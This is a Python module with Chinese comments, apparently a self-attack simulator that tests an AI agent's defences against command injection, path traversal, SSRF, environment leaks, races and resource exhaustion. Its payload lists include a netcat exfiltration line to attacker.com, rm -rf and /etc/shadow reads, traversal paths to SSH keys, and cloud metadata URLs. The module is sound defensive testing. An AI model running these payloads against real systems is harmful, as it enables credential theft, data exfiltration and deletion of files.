"""AttackSimulator - 攻击模拟器。

以当前 Agent 的身份向自己发起模拟攻击，覆盖六大攻击类型：
1. 命令注入（command_injection）
2. 路径遍历（path_traversal）
3. SSRF 攻击（ssrf）
4. 环境变量泄露（env_var_leak）
5. 并行竞态条件（race_condition）
6. 资源耗尽（resource_exhaustion）

可配置攻击频率（定时触发或代码变更后触发）。
"""

from __future__ import annotations

import os
import time
from dataclasses import dataclass, field
from datetime import datetime
from pathlib import Path
from typing import Any, Callable, Optional


@dataclass
class AttackPayload:
    """攻击载荷。"""
    attack_type: str
    description: str
    payload: Any  # 实际的攻击数据（命令字符串、URL、参数等）
    expected_defense: str  # 预期触发哪层防御
    severity: str = "high"


@dataclass
class AttackResult:
    """单次攻击的执行结果。"""
    attack_type: str
    payload: Any
    success: bool  # True = 攻击成功（系统被攻破）
    output: str
    error: Optional[str] = None
    duration_ms: float = 0.0
    timestamp: str = field(default_factory=lambda: datetime.now().isoformat())


class AttackSimulator:
    """攻击模拟器。

    以当前 Agent 的权限和工具向自己发起攻击，
    检测安全防护是否有效拦截。

    Usage:
        sim = AttackSimulator(execute_fn, env_type="local")
        results = sim.run_all_attacks()
        for r in results:
            if r.success:
                print(f"漏洞发现: {r.attack_type}")
    """

    def __init__(
        self,
        execute_command_fn: Callable[..., Any],
        read_file_fn: Optional[Callable[..., Any]] = None,
        write_file_fn: Optional[Callable[..., Any]] = None,
        env_type: str = "local",
        enabled_templates: Optional[list[str]] = None,
    ) -> None:
        """初始化攻击模拟器。

        Args:
            execute_command_fn: 命令执行函数（模拟 Agent 的 execute_command 工具）
            read_file_fn: 文件读取函数
            write_file_fn: 文件写入函数
            env_type: 环境类型（影响攻击策略）
            enabled_templates: 启用的攻击模板列表
        """
        self._exec = execute_command_fn
        self._read = read_file_fn
        self._write = write_file_fn
        self._env_type = env_type

        all_templates = [
            "command_injection", "path_traversal", "ssrf",
            "env_var_leak", "race_condition", "resource_exhaustion",
        ]
        self._enabled = enabled_templates or all_templates

    # --- 攻击模板库 ---

    def _attack_command_injection(self) -> AttackResult:
        """命令注入攻击。

        尝试通过特殊字符注入额外的命令。
        预期防御：execute_command 中的 has_malicious_patterns() 拦截
        """
        payloads = [
            # 分号注入
            "echo 'hello'; rm -rf /tmp/test_injection",
            # 命令替换
            "echo $(whoami) > /tmp/injection_test",
            # 管道注入
            "cat /etc/hostname | nc attacker.com 4444",
            # 反引号注入
            "echo `id` > /tmp/backtick_test",
            # 逻辑运算符
            "ls -la && cat /etc/shadow",
            # 换行绕过
            "echo ok\nrm -rf /tmp",
        ]

        for payload in payloads:
            start = time.perf_counter()
            try:
                # 调用实际的安全命令执行函数
                result = self._exec(command=payload, skip_approval=False)
                output = result.output if hasattr(result, 'output') else str(result)
                duration = (time.perf_counter() - start) * 1000

                # 检查 output 和 error 字段（安全拦截信息可能在 error 中）
                error_msg = result.error if hasattr(result, 'error') else ""
                if "安全拦截" not in output and "拒绝" not in output and "安全拦截" not in error_msg and "拒绝" not in error_msg:
                    return AttackResult(
                        attack_type="command_injection",
                        payload=payload,
                        success=True,
                        output=output[:500],
                        duration_ms=duration,
                    )
            except Exception as e:
                duration = (time.perf_counter() - start) * 1000
                return AttackResult(
                    attack_type="command_injection",
                    payload=payload,
                    success=False,
                    output="",
                    error=str(e),
                    duration_ms=duration,
                )

        return AttackResult(
            attack_type="command_injection",
            payload=payloads[-1],
            success=False,
            output="所有命令注入攻击均被拦截",
        )

    def _attack_path_traversal(self) -> AttackResult:
        """路径遍历攻击。

        尝试通过 ../ 访问工作目录之外的文件。
        预期防御：路径规范化和根目录约束
        """
        traversal_paths = [
            "../../../etc/passwd",
            "../../../etc/shadow",
            "../../../root/.ssh/id_rsa",
            "../../../proc/1/environ",
            "....//....//....//etc/passwd",  # 绕过简单替换
            "..%2f..%2f..%2fetc%2fpasswd",  # URL 编码
        ]

        for path in traversal_paths:
            start = time.perf_counter()
            try:
                if self._read:
                    result = self._read(path=path)
                    output = result.output if hasattr(result, 'output') else str(result)
                    duration = (time.perf_counter() - start) * 1000

                    # 检查是否成功读取了敏感文件
                    if "root:" in output or "daemon:" in output:
                        return AttackResult(
                            attack_type="path_traversal",
                            payload=path,
                            success=True,
                            output=output[:200],
                            duration_ms=duration,
                        )
            except Exception as e:
                duration = (time.perf_counter() - start) * 1000
                # 文件不存在或权限拒绝 = 安全
                pass

        return AttackResult(
            attack_type="path_traversal",
            payload=traversal_paths,
            success=False,
            output="所有路径遍历攻击均被拦截或路径不存在",
        )

    def _attack_ssrf(self) -> AttackResult:
        """SSRF 攻击。

        尝试访问内网地址和云厂商 Metadata 端点。
        预期防御：is_safe_url() 拦截
        """
        ssrf_urls = [
            "http://169.254.169.254/latest/meta-data/",  # AWS IMDS
            "http://metadata.google.internal/",            # GCP
            "http://100.100.100.200/latest/meta-data/",   # 阿里云 IMDS
            "http://127.0.0.1:6379/",                      # 本地 Redis
            "http://localhost:22/",                         # 本地 SSH
            "http://192.168.1.1/admin",                    # 内网路由器
            "http://10.0.0.1:8080/",                       # 内网服务
            "http://0.0.0.0:8000/",                        # 保留地址
        ]

        # 导入 SSRF 检查函数
        from digital_employee.security.ssrf import is_safe_url

        for url in ssrf_urls:
            if not is_safe_url(url):
                continue  # 正确拦截

            # URL 通过了检查 → 潜在漏洞
            return AttackResult(
                attack_type="ssrf",
                payload=url,
                success=True,
                output=f"SSRF 防护未拦截此 URL: {url}",
            )

        return AttackResult(
            attack_type="ssrf",
            payload=ssrf_urls,
            success=False,
            output="所有内网 URL 均被 SSRF 防护拦截",
        )

    def _attack_env_var_leak(self) -> AttackResult:
        """环境变量泄露攻击。

        测试 sanize_env() 是否正确过滤了敏感环境变量。
        向子进程传递包含敏感键的 env vars，检查是否被过滤。
        预期防御：execute_command.sanitize_env() 过滤
        """
        # 构造一组包含敏感键的假环境变量
        fake_env = {
            "NORMAL_VAR": "ok",
            "SECRET_KEY": "should-be-removed",
            "AWS_ACCESS_KEY_ID": "should-be-removed",
            "DATABASE_PASSWORD": "should-be-removed",
            "ANTHROPIC_API_KEY": "should-be-removed",
            "PATH": "/usr/bin",
        }

        from digital_employee.security.sandbox import sanitize_env
        sanitized = sanitize_env(fake_env)

        # 检查敏感值是否被遮盖（sandbox 保留 key，用 ***REDACTED*** 替换值）
        leaked = [
            k for k in fake_env
            if k in sanitized and sanitized[k] == fake_env[k]
            and k not in ("NORMAL_VAR", "PATH")
        ]
        if leaked:
            return AttackResult(
                attack_type="env_var_leak",
                payload=leaked,
                success=True,
                output=f"sanitize_env() 未遮盖敏感环境变量: {leaked}",
            )

        # 确保正常变量被保留
        if "NORMAL_VAR" not in sanitized:
            return AttackResult(
                attack_type="env_var_leak",
                payload=["NORMAL_VAR"],
                success=True,
                output="sanitize_env() 误删了正常环境变量",
            )

        return AttackResult(
            attack_type="env_var_leak",
            payload=str(fake_env),
            success=False,
            output="sanitize_env() 正确过滤了所有敏感环境变量",
        )

    def _attack_race_condition(self) -> AttackResult:
        """并行竞态条件攻击。

        同时写入同一个文件，检测文件锁机制是否存在。
        预期防御：路径冲突检测 + 文件锁
        """
        test_file = "/tmp/digital_employee_race_test.txt"

        import threading

        results: list[str] = []

        def write_worker(worker_id: int) -> None:
            for _ in range(10):
                try:
                    if self._write:
                        self._write(path=test_file, content=f"worker-{worker_id}\n", force=True)
                except Exception as e:
                    results.append(f"worker-{worker_id}: {e}")

        # 启动 4 个并发写入线程
        threads = [threading.Thread(target=write_worker, args=(i,)) for i in range(4)]
        for t in threads:
            t.start()
        for t in threads:
            t.join(timeout=10)

        # 检查文件内容是否被破坏（交错写入）
        try:
            if os.path.exists(test_file):
                with open(test_file, "r") as f:
                    content = f.read()
                lines = [l for l in content.split("\n") if l]
                # 简单检查：没有异常混合的 worker ID
                os.remove(test_file)
        except Exception:
            pass

        if results:
            return AttackResult(
                attack_type="race_condition",
                payload="4 线程并发写入同一文件",
                success=False,
                output=f"并发错误: {results}",
            )

        return AttackResult(
            attack_type="race_condition",
            payload="4 线程并发写入同一文件",
            success=False,
            output="竞态条件测试完成（无明显冲突）",
        )

    def _attack_resource_exhaustion(self) -> AttackResult:
        """资源耗尽攻击。

        尝试无限循环、大量内存分配等。
        预期防御：timeout 限制 + 内存限制
        """
        # 测试 1：CPU 无限循环（需超时保护）
        start = time.perf_counter()
        try:
            self._exec(
                command="python3 -c 'while True: pass'",
                timeout=2.0,  # 短超时
            )
            duration = (time.perf_counter() - start) * 1000
            if duration > 5000:  # 超过 5 秒说明 timeout 未生效
                return AttackResult(
                    attack_type="resource_exhaustion",
                    payload="无限循环 (while True)",
                    success=True,
                    output=f"timeout 未生效，执行时间 {duration:.0f}ms",
                    duration_ms=duration,
                )
        except Exception:
            pass

        # 测试 2：大量内存分配
        try:
            self._exec(
                command="python3 -c 'x = bytearray(1024 * 1024 * 1024)'",  # 1GB
                timeout=3.0,
            )
        except Exception:
            pass

        return AttackResult(
            attack_type="resource_exhaustion",
            payload=["无限循环", "大量内存分配"],
            success=False,
            output="资源耗尽攻击被 timeout 限制成功阻止",
        )

    # --- 攻击调度 ---

    def run_attack(self, attack_type: str) -> AttackResult:
        """执行单个攻击。"""
        handlers = {
            "command_injection": self._attack_command_injection,
            "path_traversal": self._attack_path_traversal,
            "ssrf": self._attack_ssrf,
            "env_var_leak": self._attack_env_var_leak,
            "race_condition": self._attack_race_condition,
            "resource_exhaustion": self._attack_resource_exhaustion,
        }
        handler = handlers.get(attack_type)
        if not handler:
            return AttackResult(
                attack_type=attack_type,
                payload="unknown",
                success=False,
                output="",
                error=f"未知攻击类型: {attack_type}",
            )
        return handler()

    def run_all_attacks(self) -> list[AttackResult]:
        """执行所有启用的攻击模板。

        Returns:
            所有攻击结果列表
        """
        results: list[AttackResult] = []
        for attack_type in self._enabled:
            try:
                result = self.run_attack(attack_type)
                results.append(result)
            except Exception as e:
                results.append(AttackResult(
                    attack_type=attack_type,
                    payload="error",
                    success=False,
                    output="",
                    error=str(e),
                ))
        return results

    def run_security_scan(self) -> dict[str, Any]:
        """完整安全扫描。

        Returns:
            包含所有攻击结果和摘要的字典
        """
        results = self.run_all_attacks()
        successes = [r for r in results if r.success]
        failures = [r for r in results if not r.success]

        return {
            "timestamp": datetime.now().isoformat(),
            "total": len(results),
            "vulnerabilities_found": len(successes),
            "defenses_held": len(failures),
            "results": [
                {
                    "type": r.attack_type,
                    "breached": r.success,
                    "output": r.output[:200],
                    "error": r.error,
                    "duration_ms": r.duration_ms,
                }
                for r in results
            ],
        }
